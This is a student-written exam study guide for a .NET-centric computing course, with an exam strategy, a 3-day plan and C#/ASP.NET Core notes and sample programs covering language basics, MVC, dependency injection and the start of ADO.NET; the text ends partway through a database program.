# NET Centric Computing: 3-day exam guide

Dec 16, 2026 · @Saugat-CTS

## How to score 50+

The same dozen topics fill most of every paper, so master those first and cover the rest at short-answer depth. The paper (CSC367) is 60 marks in 3 hours, and the pass mark is 24.

- **Section A:** attempt 2 of 3 long questions.
- **Section B:** attempt 8 of 9 short questions.
- **Marks:** the question bank does not print marks per question. The usual split that adds up to 60 is 2 × 10 + 8 × 5, and this guide assumes it.

You can skip only one short question, so leave no unit out. A realistic route to 50 is 16–17 out of 20 in Section A and 34 out of 40 in Section B, a little over 4 per short answer.

### What the papers repeat

Counted from the five papers on the current syllabus: 2078, 2079, 2080, 2081 and 2082.

| Topic | Years asked | Unit |
| --- | --- | --- |
| ADO.NET or EF Core program | 78, 79, 80, 81, 82 | 5 |
| State management (session, cookies, query string, hidden field) | 78, 79, 80, 81, 82 | 6 |
| Client-side form validation, mostly jQuery | 78, 79, 80, 81, 82 | 7 |
| A web attack (SQL injection, XSS, CSRF, open redirect) | 78, 79, 80, 81, 82 | 8 |
| Controllers, Razor, tag helpers | 79, 80, 81, 82 | 4 |
| Roles, claims, policies | 79, 80, 81, 82 | 8 |
| Build, run, test, deploy with the .NET CLI | 78, 79, 80, 81 | 2, 9 |
| MVC pattern | 79, 80, 81 | 3 |
| Dependency injection and IoC | 79, 80, 81 | 4 |
| Collections and generics | 79, 80, 81 | 1 |
| Lambda expressions | 79, 80, 82 | 1 |
| HTTP and request/response messages | 78, 79, 82 | 3 |
| Docker and containers | 78, 79, 82 | 9 |
| Single page applications | 79, 80, 82 | 7 |
| .NET architecture and comparisons | 78, 79, 82 | 2 |
| Hosting models and Kestrel | 79, 81 | 9 |
| Custom exceptions | 78, 81 | 1 |
| Attributes (named and positional) | 78, 81 | 1 |
| Partial and sealed classes | 80, 82 | 1 |
| Delegates and events | 79, 80 | 1 |
| URL routing | 78, 80 | 4 |

The 2076 paper covers classic ASP and VBScript, so skip it.

### How to write for marks

- **Short answer (about 13 minutes):** a 2-line definition, 4–5 points, then a small code snippet or diagram.
- **Long answer (about 30 minutes):** definition, labelled diagram or table, full program, expected output, and a 2-line explanation.
- **Comparisons:** always a table with at least 5 rows.
- **Code:** write the class, the key lines and comments. If you forget a `using` line, carry on, because the logic matters more.
- **Parts:** many questions join two topics, such as "partial class; session state". Answer both halves under separate headings.
- **Time:** 60 minutes on Section A, 105 on Section B and 15 to check.

## 3-day study plan

Learn each topic by reading it once, closing the guide, and writing the answer by hand. Handwriting the code matters most, because that is what the exam tests.

### Day 1: C# and foundations (Units 1, 2, 3)

- [ ] Morning: Unit 1 theory, then hand-write the generics, custom exception and delegate/event programs
- [ ] Afternoon: Unit 1 lambda, LINQ, async file read, attributes
- [ ] Evening: Units 2 and 3, and draw the compilation and MVC diagrams from memory
- [ ] Before bed: answer 2079 A1 and 2081 A1 without notes

### Day 2: the highest-scoring day (Units 4, 5, 6)

- [ ] Morning: Unit 4 controllers, Razor, tag helpers, validation, routing, dependency injection
- [ ] Afternoon: Unit 5, and write the ADO.NET program and the EF Core CRUD program twice each
- [ ] Evening: Unit 6, with the query string and hidden field program
- [ ] Before bed: answer 2080 A1 and 2081 A3 without notes

### Day 3: security, client side, deployment, mock exam (Units 7, 8, 9)

- [ ] Morning: Unit 7 jQuery validation, then Unit 8 attacks and role/claim/policy code
- [ ] Early afternoon: Unit 9 hosting, Docker, deployment steps
- [ ] Late afternoon: sit the full 2082 paper in 3 hours, by hand
- [ ] Evening: fix weak answers, then go through the final checklist at the end of this guide

If you fall behind, protect Units 4, 5, 6 and 8 first, because they carry 25 of the 45 teaching hours.

## Unit 1: C# language preliminaries (8 hrs)

Expect one long question or part of one, plus one or two short ones. Programs on generics, custom exceptions and inheritance are the likeliest.

### Classes, constructors, properties, indexers

- **Constructor:** a special method with the class name and no return type, run when an object is created. Types: default, parameterized, copy, static, private.
- **Property:** a member with `get` and `set` accessors that controls access to a private field. It gives encapsulation.
- **Indexer:** lets an object be indexed like an array, using `this[...]`.

| Property | Indexer |
| --- | --- |
| Accessed by name: `obj.Name` | Accessed by index: `obj[0]` |
| Has its own name | Always named `this` |
| Takes no parameters | Takes at least one parameter |
| Can be static | Cannot be static |
| Cannot be overloaded | Can be overloaded |

```csharp
class Week
{
    private string[] d = new string[7];
    public string this[int i]          // indexer
    {
        get { return d[i]; }
        set { d[i] = value; }
    }
}
// Usage
var w = new Week();
w[0] = "Sunday";
Console.WriteLine(w[0]);               // Sunday
```

### Arrays and strings

- **Single:** `int[] a = {1, 2, 3};`
- **Rectangular:** `int[,] m = new int[2, 3];` every row has the same length.
- **Jagged:** `int[][] j = new int[2][];` each row can differ in length.
- **String:** immutable, so each change creates a new object. Use `StringBuilder` for many changes.

### Inheritance and polymorphism (2081 B10)

Inheritance lets a class reuse members of a base class. `base` calls the base constructor or a base method. Polymorphism means one interface with many forms.

- **Compile-time:** method and operator overloading.
- **Run-time:** method overriding with `virtual` and `override`.

```csharp
class Employee
{
    protected string Name;
    protected double Salary;
    public Employee(string n, double s) { Name = n; Salary = s; }
    public virtual double Pay() { return Salary; }
    public void Display()
    {
        Console.WriteLine($"{GetType().Name} {Name}: {Pay()}");
    }
}
class Engineer : Employee
{
    double bonus;
    public Engineer(string n, double s, double b) : base(n, s) { bonus = b; }
    public override double Pay() { return Salary + bonus; }
}
class Doctor : Employee
{
    int shifts; double rate;
    public Doctor(string n, double s, int sh, double r) : base(n, s)
    { shifts = sh; rate = r; }
    public override double Pay() { return base.Pay() + shifts * rate; }
}
// In Main
Employee[] staff = { new Engineer("Ram", 50000, 10000),
                     new Doctor("Sita", 60000, 5, 2000) };
foreach (var e in staff) e.Display();
// Engineer Ram: 60000
// Doctor Sita: 70000
```

### Method hiding vs overriding

| Hiding | Overriding |
| --- | --- |
| Uses `new` | Uses `virtual` in base, `override` in derived |
| Base method need not be virtual | Base method must be virtual, abstract or override |
| Chosen by the reference type | Chosen by the actual object type |
| Compile-time binding | Run-time binding |
| Signature must match, return type may differ | Signature and return type must match (C# 9 allows a more derived return type) |

```csharp
class Parent
{
    public void A() { Console.WriteLine("Parent A"); }
    public virtual void B() { Console.WriteLine("Parent B"); }
}
class Child : Parent
{
    public new void A() { Console.WriteLine("Child A"); }
    public override void B() { Console.WriteLine("Child B"); }
}
Parent q = new Child();
q.A();   // Parent A  (hidden)
q.B();   // Child B   (overridden)
```

### Abstract class, interface, sealed class (Model A1)

| Point | Abstract class | Interface | Sealed class |
| --- | --- | --- | --- |
| Purpose | Partial base for related classes | Contract for any class | Stops inheritance |
| Object creation | Not allowed | Not allowed | Allowed |
| Can be inherited | Yes | Implemented | No |
| Method bodies | Abstract and normal methods | Normally none (default bodies from C# 8) | All have bodies |
| Constructor and fields | Yes | No instance fields or constructors | Yes |
| Multiple inheritance | One base class only | Many interfaces | Not applicable |
| Use when | Classes share code | Unrelated classes share behaviour | Behaviour must not be changed |

```csharp
abstract class Shape
{
    public abstract double Area();           // no body
    public void Print() { Console.WriteLine($"Area = {Area():F2}"); }
}
sealed class Circle : Shape                  // cannot be inherited
{
    double r;
    public Circle(double r) { this.r = r; }
    public override double Area() { return Math.PI * r * r; }
}
Shape sh = new Circle(2);
sh.Print();                                  // Area = 12.57
```

### Partial class (2080 A3, 2082 B10)

A partial class splits one class across several files with the `partial` keyword. The compiler merges them into one class.

- Several developers can work on one class at once.
- Generated code stays separate from your own code.
- Large classes become easier to read.
- All parts need the same name, namespace and access modifier.

```csharp
// File1.cs
public partial class Student { public string Name = "Ram"; }
// File2.cs
public partial class Student { public void Show() { Console.WriteLine(Name); } }
```

### Struct vs enum (2078 A1)

| Struct | Enum |
| --- | --- |
| Groups related variables of different types | Set of named integer constants |
| Can have fields, methods, constructors | Only named constants |
| `struct Point { public int X, Y; }` | `enum Day { Sun, Mon, Tue }` |
| Values assigned at run time | Values fixed at compile time, starting from 0 |
| Use for small data such as a point | Use for fixed choices such as days |

Both are value types. A struct cannot inherit from a class, but it can implement interfaces.

### Delegates and events (2079 B12, 2080 A3)

- **Delegate:** a type-safe reference to a method. It can be passed as a parameter. A multicast delegate holds several methods, added with `+=`.
- **Event:** a notification sent by an object (publisher) to its subscribers when something happens.
- **Relation:** an event is built on a delegate. The delegate defines the signature of the handler, and the event restricts outsiders to `+=` and `-=`, so only the publisher can raise it.

```csharp
delegate void PriceHandler(int p);              // 1. delegate
class Stock                                     // publisher
{
    public event PriceHandler? PriceChanged;    // 2. event
    public void SetPrice(int p)
    {
        PriceChanged?.Invoke(p);                // 3. raise
    }
}
// Subscriber
var s = new Stock();
s.PriceChanged += p => Console.WriteLine($"New price: {p}");
s.SetPrice(500);                                // New price: 500
```

### Collections and generics (2079 A1, 2080 B10, 2081 A1)

| Non-generic | Generic |
| --- | --- |
| `System.Collections` | `System.Collections.Generic` |
| Stores `object` | Stores one declared type `T` |
| Not type safe, errors at run time | Type safe, errors at compile time |
| Boxing and unboxing, slower | No boxing, faster |
| `ArrayList`, `Hashtable`, `Stack`, `Queue` | `List<T>`, `Dictionary<K,V>`, `Stack<T>`, `Queue<T>` |

For "collection vs generics": a collection is a class that stores a group of objects and grows as needed. Generics is a language feature that lets a class or method work with any type through a placeholder `T`. Generic collections combine both.

```csharp
class Box<T>
{
    private T item;                              // member variable
    public Box(T item) { this.item = item; }     // constructor
    public T Item                                // property
    {
        get { return item; }
        set { item = value; }
    }
    public void Show()                           // method
    {
        Console.WriteLine($"{typeof(T).Name}: {item}");
    }
}
var b = new Box<int>(10);
b.Show();                                        // Int32: 10

ArrayList a = new ArrayList() { 1, "two", 3.0 }; // mixed types
List<string> names = new List<string>() { "Ram", "Sita" };
names.Add("Hari");
foreach (string n in names) Console.WriteLine(n);
```

### Exceptions and custom exceptions (2078 A1, 2081 A1)

An exception is a run-time error that stops normal flow. Handling it prevents a crash, shows a useful message, releases resources and separates error code from logic. Keywords: `try`, `catch`, `finally`, `throw`.

```csharp
class InvalidSubjectException : Exception
{
    public InvalidSubjectException(string m) : base(m) { }
}
class Check
{
    public static void Subject(string n)
    {
        if (n != "C#")
            throw new InvalidSubjectException($"Invalid subject: {n}. Only C# is allowed.");
        Console.WriteLine("Valid subject");
    }
}
try { Check.Subject("Java"); }
catch (InvalidSubjectException ex) { Console.WriteLine("Error: " + ex.Message); }
finally { Console.WriteLine("Done"); }
// Error: Invalid subject: Java. Only C# is allowed.
// Done
```

### File I/O (Model B14)

The `System.IO` namespace has `File`, `FileStream`, `StreamReader` and `StreamWriter`.

```csharp
using (StreamWriter sw = new StreamWriter("a.txt")) { sw.WriteLine("Hello"); }
using (StreamReader sr = new StreamReader("a.txt")) { Console.WriteLine(sr.ReadToEnd()); }
```

### Lambda expressions (2079, 2080, 2082)

A lambda is a short anonymous function written with `=>`. It is used with delegates, events and LINQ.

| Expression lambda | Statement lambda |
| --- | --- |
| One expression on the right | A block in `{ }` |
| Result returned automatically | Needs `return` to give a value |
| `x => x * x` | `x => { int r = x * x; return r; }` |

```csharp
Func<int, int> square = x => x * x;
Func<int, int, int> max = (a, b) => { if (a > b) return a; return b; };
Console.WriteLine(square(5));   // 25
Console.WriteLine(max(3, 8));   // 8
```

### LINQ (2078 B12)

LINQ (Language Integrated Query) queries collections, databases and XML using one C# syntax. Benefits: compile-time checking, less code, and the same syntax for every source.

```csharp
int[] n = { 5, 2, 8, 1, 10 };
// Query syntax
var q1 = from x in n where x % 2 == 0 orderby x select x;
// Method syntax
var q2 = n.Where(x => x % 2 == 0).OrderBy(x => x);
Console.WriteLine(string.Join(",", q1));   // 2,8,10
```

### Async and await (Model B5, 2082 A1)

`async` marks a method that can be paused. `await` waits for a task without blocking the thread. Return types are `Task`, `Task<T>` or `void` (event handlers only).

- The user interface stays responsive.
- A web server's thread is freed during I/O, so it serves more requests.
- Code reads like normal sequential code.
- Errors are handled with ordinary `try`/`catch`.

```csharp
class Program
{
    static async Task<string> ReadFileAsync(string path)
    {
        using StreamReader r = new StreamReader(path);
        return await r.ReadToEndAsync();
    }
    static async Task Main()
    {
        try
        {
            string text = await ReadFileAsync("data.txt");
            Console.WriteLine(text);
        }
        catch (FileNotFoundException) { Console.WriteLine("File not found"); }
    }
}
```

### Attributes (2078 B5, 2081 A1)

An attribute adds metadata to code, written in `[ ]`, and is read at run time through reflection. Examples: `[Obsolete]`, `[Serializable]`, `[Required]`.

| Positional parameter | Named parameter |
| --- | --- |
| Goes to the attribute's constructor | Sets a public property or field |
| Required | Optional |
| Order matters, comes first | Any order, comes after positional |
| `"Ram"` below | `Version = 1.2` below |

```csharp
[AttributeUsage(AttributeTargets.Class | AttributeTargets.Method, AllowMultiple = false)]
class AuthorAttribute : Attribute
{
    public string Name { get; }              // positional
    public double Version { get; set; }      // named
    public AuthorAttribute(string name) { Name = name; }
}
[Author("Ram", Version = 1.2)]
class Report { }
```

- **Targets:** say where it may be used, such as `Class`, `Method`, `Property` or `All`.
- **Multiple attributes:** stack them, or write `[A, B]`. Set `AllowMultiple = true` to repeat the same one.

## Unit 2: Introduction to ASP.NET (3 hrs)

Prepare one full answer on .NET architecture and one on the .NET CLI commands. Between them they cover most questions from this unit.

### .NET architecture (2078 B5, 2082 B5, Model A3)

.NET is a platform for building desktop, web, mobile and cloud applications in several languages.

*Diagram: C# is compiled twice: to MSIL, then to native code (.NET compilation and execution)*

Draw this diagram in any architecture answer, then explain the parts:

- **CLR (Common Language Runtime):** runs the program. It handles JIT compilation, memory, garbage collection, exceptions, threads and security.
- **CLI (Common Language Infrastructure):** the open specification that the CLR implements. It is different from the .NET CLI command tool.
- **MSIL / CIL:** CPU-independent intermediate code produced by the compiler.
- **JIT compiler:** converts MSIL into native code at run time, method by method.
- **CTS (Common Type System):** defines data types, so `int` in C# and `Integer` in VB are both `System.Int32`.
- **CLS (Common Language Specification):** rules that let .NET languages work together.
- **Class library (BCL/FCL):** ready classes for I/O, collections, data and web.

### Design principles

- **Interoperability:** works with existing code such as COM and native libraries.
- **Language independence:** through CTS and CLS.
- **Portability:** MSIL runs wherever a CLR exists.
- **Simplified deployment:** assemblies carry their own metadata.
- **Security:** type safety and verification.
- **Memory management:** automatic garbage collection.

### .NET Framework vs .NET Core vs Mono

| Point | .NET Framework | .NET Core / .NET | Mono |
| --- | --- | --- | --- |
| Platform | Windows only | Windows, Linux, macOS | Cross-platform, including mobile |
| Source | Mostly closed | Open source | Open source |
| Performance | Good | High | Moderate |
| Deployment | Installed system-wide | Side by side or self-contained | With the app |
| Main use | Older Windows and Web Forms apps | Modern web, cloud, microservices | Xamarin, Unity |
| Status | 4.8.x is the last line | Active; .NET 5 onward dropped "Core" | Merged into .NET for mobile |

### .NET vs ASP.NET (2079 B8)

| .NET | ASP.NET |
| --- | --- |
| Complete development platform | Web framework built on .NET |
| Desktop, web, mobile, cloud, games | Web apps and Web APIs |
| Has the CLR and base class library | Adds HTTP, routing, MVC, Razor |
| Example: console app | Example: college website |

### ASP.NET family

- **Web Forms (2079 A1):** event-driven pages (`.aspx`) built from server controls. Its purpose is fast form-based development that feels like desktop programming. It uses ViewState and runs on Windows only.
- **ASP.NET MVC:** separates model, view and controller, with full control over HTML.
- **Web API:** builds HTTP services that return JSON or XML.
- **ASP.NET Core:** a cross-platform redesign that unifies MVC and Web API.

### .NET CLI: build, run, test, deploy (2078 A2, 2079 B8, 2080 A3, 2081 B4)

```bash
dotnet --version                  # check the SDK
dotnet new mvc -n MyApp           # create a project
cd MyApp
dotnet restore                    # download NuGet packages
dotnet build                      # compile to MSIL
dotnet run                        # build and run
dotnet new xunit -n MyApp.Tests   # create a test project
dotnet test                       # run tests
dotnet publish -c Release -o out  # files ready to deploy
```

A unit test follows Arrange, Act, Assert:

```csharp
public class CalcTests
{
    [Fact]
    public void Add_TwoNumbers_ReturnsSum()
    {
        var calc = new Calculator();      // Arrange
        int result = calc.Add(2, 3);      // Act
        Assert.Equal(5, result);          // Assert
    }
}
```

Two deployment types:

| Framework-dependent | Self-contained |
| --- | --- |
| Needs .NET runtime on the server | Runtime is packed with the app |
| Small size | Large size |
| `dotnet publish -c Release` | `dotnet publish -c Release -r linux-x64 --self-contained true` |

Full server steps are in Unit 9.

## Unit 3: HTTP and ASP.NET Core (3 hrs)

The MVC pattern and the HTTP message format are the two answers to know by heart.

### HTTP and its messages (2078 B6, 2079 B9)

HTTP (HyperText Transfer Protocol) is a stateless, application-layer request/response protocol between client and server.

**Request format:** request line, headers, blank line, optional body.

```http
POST /students/create HTTP/1.1
Host: www.college.edu.np
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

name=Ram&age=22
```

**Response format:** status line, headers, blank line, body.

```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 20

<h1>Student Ram</h1>
```

| Method | Use | Status code | Meaning |
| --- | --- | --- | --- |
| GET | Read | 200 / 201 | OK / Created |
| POST | Create | 301 / 302 | Moved / Found (redirect) |
| PUT | Replace | 400 / 401 | Bad request / Unauthorized |
| PATCH | Partial update | 403 / 404 | Forbidden / Not found |
| DELETE | Remove | 500 | Internal server error |

### Four ways to read an HTTP response (2082 B6)

Use `HttpClient` to call the service, then read the body in any of these ways:

```csharp
using HttpClient client = new HttpClient();
HttpResponseMessage res = await client.GetAsync(url);
res.EnsureSuccessStatusCode();

string text   = await res.Content.ReadAsStringAsync();              // 1. string
byte[] bytes  = await res.Content.ReadAsByteArrayAsync();           // 2. bytes, e.g. image
Stream stream = await res.Content.ReadAsStreamAsync();              // 3. stream, large data
Product? p    = await res.Content.ReadFromJsonAsync<Product>();     // 4. JSON to object
```

Also mention `res.StatusCode` and `res.Headers` for the status and headers.

### MVC pattern (2079 B9, 2080 B4, 2081 B5)

MVC splits an application into three parts so that each has one responsibility.

*Diagram: The controller handles the request, the view builds the HTML (MVC request flow)*

- **Model:** data, business rules and validation.
- **View:** the user interface, written in Razor.
- **Controller:** receives the request, uses the model and picks the view.

**Why it matters:**

- Separation of concerns makes code easier to maintain.
- Designers and programmers can work in parallel.
- Controllers and models can be unit tested.
- One model can serve many views.
- Full control over HTML, and clean URLs through routing.

**For "patterns-based way to build dynamic websites" (2081 B5):** explain the diagram, then name the features that support it: routing, model binding, validation, dependency injection, filters, Razor and tag helpers.

### ASP.NET Core architecture (Model B6)

A request reaches Kestrel, passes through a middleware pipeline, and ends at an endpoint such as a controller action. The response travels back through the same middleware in reverse.

```csharp
var builder = WebApplication.CreateBuilder(args);
builder.Services.AddControllersWithViews();      // register services

var app = builder.Build();
app.UseStaticFiles();                            // middleware, order matters
app.UseRouting();
app.UseAuthentication();
app.UseAuthorization();
app.MapControllerRoute("default", "{controller=Home}/{action=Index}/{id?}");
app.Run();
```

In .NET 5 and earlier, the same code sits in `Startup.cs`, in `ConfigureServices()` and `Configure()`.

| ASP.NET (traditional) | ASP.NET Core |
| --- | --- |
| Windows only | Cross-platform |
| Runs on IIS | Kestrel, IIS, Nginx, Apache, Docker |
| `web.config`, `Global.asax` | `appsettings.json`, `Program.cs` |
| No built-in DI container | Built-in DI |
| HTTP modules and handlers | Lightweight middleware |
| Depends on `System.Web` | Modular NuGet packages |

### Project structure and conventions

- `Controllers/`: names end in `Controller`.
- `Models/`: data classes.
- `Views/<Controller>/<Action>.cshtml`: matched by name.
- `wwwroot/`: static files such as CSS and JavaScript.
- `appsettings.json`: settings and connection strings.
- `Program.cs`: entry point.

### ASP.NET Web Forms vs ASP.NET MVC

| Web Forms | MVC |
| --- | --- |
| Event driven, page controller | Front controller with routing |
| Uses ViewState | No ViewState |
| URL maps to an `.aspx` file | URL maps to an action |
| Server controls generate HTML | Full control of HTML |
| Hard to unit test | Easy to unit test |

### Common web architectures

- **Monolithic:** the whole app is one unit.
- **N-tier / layered:** presentation, business and data layers.
- **Clean architecture:** business logic sits at the centre and does not depend on the database or UI.
- **Microservices:** small services deployed independently.

## Unit 4: ASP.NET Core MVC applications (10 hrs)

This is the largest unit. Learn one small Student example and reuse it for controller, Razor, tag helper, validation and routing questions.

### Creating a controller (2080 B5, 2081 A2)

A controller is a class that handles requests. Its public methods are called actions. Rules: put it in `Controllers/`, end the name with `Controller`, and inherit from `Controller`.

**Steps**

1. Create the project: `dotnet new mvc -n College`.
2. Add a model in `Models/Student.cs`.
3. Add `StudentController.cs` in `Controllers/`.
4. Write an action that returns `View(model)`.
5. Add the view at `Views/Student/Index.cshtml`.
6. Run and open `/Student/Index`.

```csharp
// Models/Student.cs
public class Student
{
    public int Id { get; set; }
    public string Name { get; set; } = "";
}

// Controllers/StudentController.cs
public class StudentController : Controller
{
    public IActionResult Index()
    {
        var list = new List<Student>
        {
            new Student { Id = 1, Name = "Ram" },
            new Student { Id = 2, Name = "Sita" }
        };
        return View(list);
    }
}
```

```html
@* Views/Student/Index.cshtml *@
@model List<Student>
<h2>Students</h2>
<ul>
@foreach (var s in Model)
{
    <li>@s.Id - @s.Name</li>
}
</ul>
```

**Requirements for rendering HTML:** a controller action, a matching `.cshtml` view, a route, `AddControllersWithViews()` in `Program.cs`, and optionally a model and a layout page.

### Action results (Model A2)

`IActionResult` is the general return type, so one action can return different results.

| Result type | Helper method | Returns |
| --- | --- | --- |
| ViewResult | `View()` | HTML page |
| PartialViewResult | `PartialView()` | Part of a page |
| JsonResult | `Json(obj)` | JSON |
| ContentResult | `Content("hi")` | Plain text |
| RedirectResult | `Redirect(url)` | Redirect to a URL |
| RedirectToActionResult | `RedirectToAction("Index")` | Redirect to an action |
| FileResult | `File(bytes, type)` | File download |
| OkResult, NotFoundResult, BadRequestResult | `Ok()`, `NotFound()`, `BadRequest()` | Status code |

### Razor syntax (2079 B11, 2081 A2)

Razor is a view engine that mixes C# with HTML in `.cshtml` files. C# runs on the server, and only HTML goes to the browser. `@` switches from HTML to C#.

```html
@{ var name = "Ram"; int marks = 55; }        @* code block *@
<p>Hello @name, total: @(marks + 5)</p>       @* expressions *@
@if (marks >= 24) { <p>Pass</p> } else { <p>Fail</p> }
@for (int i = 1; i <= 3; i++) { <span>@i</span> }
```

Other directives: `@model`, `@using`, `@inject`, `@section`, `@RenderBody()`.

### Tag helpers (2079 B11, 2080 B11)

A tag helper lets server-side code create and change HTML elements in Razor files, using attributes such as `asp-for`.

**What they provide**

- HTML-friendly syntax that designers can read.
- IntelliSense and compile-time checks.
- Correct URLs, names and ids generated from routes and models.
- Automatic anti-forgery tokens in forms.
- Reusable custom tags.

```html
@addTagHelper *, Microsoft.AspNetCore.Mvc.TagHelpers

<form asp-controller="Student" asp-action="Create" method="post">
    <label asp-for="Name"></label>
    <input asp-for="Name" />
    <span asp-validation-for="Name"></span>
    <button type="submit">Save</button>
</form>
<a asp-controller="Student" asp-action="Details" asp-route-id="1">View</a>
```

| Tag helper | HTML helper |
| --- | --- |
| `<input asp-for="Name" />` | `@Html.TextBoxFor(m => m.Name)` |
| Looks like HTML | Looks like C# |
| Attribute based | Method based |

### Capturing Razor output (2082 A2)

Normally `View()` writes HTML straight to the response. To capture it as a string (for an email or PDF), run the view yourself with a `StringWriter`.

**Process:** find the view, create a `ViewContext` that writes to a `StringWriter`, call `RenderAsync`, then read the string.

```csharp
public class ReportController : Controller
{
    private readonly ICompositeViewEngine _engine;
    public ReportController(ICompositeViewEngine engine) { _engine = engine; }

    private async Task<string> RenderAsync(string viewName, object model)
    {
        ViewData.Model = model;
        using var writer = new StringWriter();
        var result = _engine.FindView(ControllerContext, viewName, false);
        if (result.View == null) throw new Exception("View not found");
        var ctx = new ViewContext(ControllerContext, result.View, ViewData,
                                  TempData, writer, new HtmlHelperOptions());
        await result.View.RenderAsync(ctx);
        return writer.ToString();          // captured HTML
    }
}
```

**Features that generate HTML and separate concerns:** Razor views, layouts and `_ViewStart`, partial views, view components, tag helpers, HTML helpers, strongly typed models, and the MVC pattern itself.

### Model binding and validation (Model B7)

Model binding maps request data to action parameters by name. It reads form values first, then route values, then the query string. JSON bodies use `[FromBody]`.

```csharp
public class Student
{
    public int Id { get; set; }

    [Required(ErrorMessage = "Name is required")]
    [StringLength(50, MinimumLength = 3)]
    public string Name { get; set; } = "";

    [Required, EmailAddress]
    public string Email { get; set; } = "";

    [Range(18, 60)]
    public int Age { get; set; }

    [RegularExpression(@"^\d{10}$", ErrorMessage = "Enter 10 digits")]
    public string Phone { get; set; } = "";
}

[HttpGet]
public IActionResult Create() { return View(); }

[HttpPost]
[ValidateAntiForgeryToken]
public IActionResult Create(Student s)       // bound from the form
{
    if (!ModelState.IsValid) return View(s); // show errors again
    // save to database
    return RedirectToAction("Index");
}
```

### URL routing (2078 B8, 2080 B6)

Routing matches an incoming URL to a controller action.

| Conventional routing | Attribute routing |
| --- | --- |
| Defined once in `Program.cs` | Written on the controller or action |
| Best for MVC pages | Best for Web APIs |
| `{controller=Home}/{action=Index}/{id?}` | `[Route("api/[controller]")]`, `[HttpGet("{id}")]` |

With the default pattern, `/Student/Details/5` calls `Details(5)` in `StudentController`.

**Features:** clean and SEO-friendly URLs, default values, optional parameters, constraints such as `{id:int}`, URL generation from route names, and URLs independent of physical files.

### Web API returning JSON (Model A2)

An API controller inherits `ControllerBase` and uses `[ApiController]`, which adds automatic validation and binding.

```csharp
public class Product
{
    public int ProductId { get; set; }
    public string Name { get; set; } = "";
    public decimal Price { get; set; }
    public string Category { get; set; } = "";
}

[Route("api/[controller]")]
[ApiController]
public class ProductsController : ControllerBase
{
    private readonly AppDbContext _db;
    public ProductsController(AppDbContext db) { _db = db; }

    [HttpGet]                                   // GET api/products
    public async Task<IActionResult> GetAll() => Ok(await _db.Products.ToListAsync());

    [HttpGet("{id}")]                           // GET api/products/1
    public async Task<IActionResult> Get(int id)
    {
        var p = await _db.Products.FindAsync(id);
        return p == null ? NotFound() : Ok(p);
    }

    [HttpPost]                                  // POST api/products
    public async Task<IActionResult> Create(Product p)
    {
        _db.Products.Add(p);
        await _db.SaveChangesAsync();
        return CreatedAtAction(nameof(Get), new { id = p.ProductId }, p);
    }

    [HttpPut("{id}")]                           // PUT api/products/1
    public async Task<IActionResult> Update(int id, Product p)
    {
        if (id != p.ProductId) return BadRequest();
        _db.Products.Update(p);
        await _db.SaveChangesAsync();
        return NoContent();
    }

    [HttpDelete("{id}")]                        // DELETE api/products/1
    public async Task<IActionResult> Delete(int id)
    {
        var p = await _db.Products.FindAsync(id);
        if (p == null) return NotFound();
        _db.Products.Remove(p);
        await _db.SaveChangesAsync();
        return NoContent();
    }
}
```

### Extracting values from JSON (2082 B4)

```csharp
using System.Text.Json;

class Movie
{
    public string Name { get; set; } = "";
    public string Genre { get; set; } = "";
}

string json = "{\"name\":\"Inception\",\"genre\":\"Sci-Fi\"}";
var options = new JsonSerializerOptions { PropertyNameCaseInsensitive = true };
Movie? m = JsonSerializer.Deserialize<Movie>(json, options);
Console.WriteLine($"{m!.Name}, {m.Genre}");        // Inception, Sci-Fi
```

If the JSON in the question is nested, use `JsonDocument.Parse(json).RootElement.GetProperty("movie").GetProperty("name").GetString()`.

### Dependency injection and IoC container (2079 B10, 2080 B9, 2081 B9)

**Dependency injection (DI)** gives a class the objects it needs from outside, instead of the class creating them with `new`. **Inversion of Control (IoC)** is the principle: control of object creation moves from the class to a container. The **IoC container** creates, injects and disposes those objects.

- Loose coupling between classes.
- Easy unit testing with fake objects.
- One place to change an implementation.
- Types of injection: constructor (default), method (`[FromServices]`) and property (not built in).

```csharp
public interface IMessageService { string Send(); }
public class EmailService : IMessageService
{
    public string Send() { return "Email sent"; }
}

// Program.cs: register
builder.Services.AddScoped<IMessageService, EmailService>();

// Controller: inject
public class HomeController : Controller
{
    private readonly IMessageService _service;
    public HomeController(IMessageService service) { _service = service; }
    public IActionResult Index() { return Content(_service.Send()); }
}
```

**Two service types managed by the container (2080 B9)**

- **Framework services:** supplied by ASP.NET Core, such as `ILogger` and `IConfiguration`. Many are registered already, others by calls like `AddControllersWithViews()`.
- **Application services:** your own classes, registered with one of the lifetimes below.

**Service lifetimes (2081 B9)**

| Lifetime | Object created | Register with | Use for |
| --- | --- | --- | --- |
| Transient | Every time it is requested | `AddTransient<I, C>()` | Light, stateless services |
| Scoped | Once per HTTP request | `AddScoped<I, C>()` | `DbContext`, repositories |
| Singleton | Once for the whole app | `AddSingleton<I, C>()` | Cache, configuration |

**Container life cycle:** register the service, resolve it when a class asks, then dispose it when its lifetime ends.

## Unit 5: Working with databases (6 hrs)

Every paper since 2078 asks for a database program, often as a long question. Memorise one ADO.NET program and one EF Core program, then change only the table and column names.

### ADO.NET components (Model B8, 2080 B6, 2082 A3)

ADO.NET is a set of classes for connecting to a database, running commands and reading results.

| Component | Role |
| --- | --- |
| `SqlConnection` | Opens the link to the database |
| `SqlCommand` | Runs SQL or a stored procedure |
| `SqlDataReader` | Reads rows forward-only, read-only, while connected |
| `SqlDataAdapter` | Bridge between the database and a `DataSet` |
| `DataSet` / `DataTable` | In-memory copy of data, works disconnected |

**Command methods:** `ExecuteReader()` for SELECT, `ExecuteNonQuery()` for INSERT, UPDATE and DELETE, `ExecuteScalar()` for one value.

**Role of the adapter (2080 B6):** `Fill()` opens the connection, loads rows into a `DataSet` and closes it. `Update()` sends changes back, using its Select, Insert, Update and Delete commands.

| Connected (DataReader) | Disconnected (DataAdapter) |
| --- | --- |
| Connection stays open | Opens only for fill and update |
| Fast, low memory | Uses more memory |
| Forward-only, read-only | Move in any direction, editable |

### ADO.NET: read with a condition (2079 B7, 2082 A3)

Books priced over 1000 from `BOOK(ID, NAME, PRICE)`:

```csharp
using Microsoft.Data.SqlClient;

public static void GetBooks()
{
    string cs = "Server=.;Database=Library;Trusted_Connection=True;TrustServerCertificate=True";
    string sql = "SELECT ID, NAME, PRICE FROM BOOK WHERE PRICE > @price";

    using SqlConnection con = new SqlConnection(cs);       // 1. connection
    using SqlCommand cmd = new SqlCommand(sql, con);       // 2. command
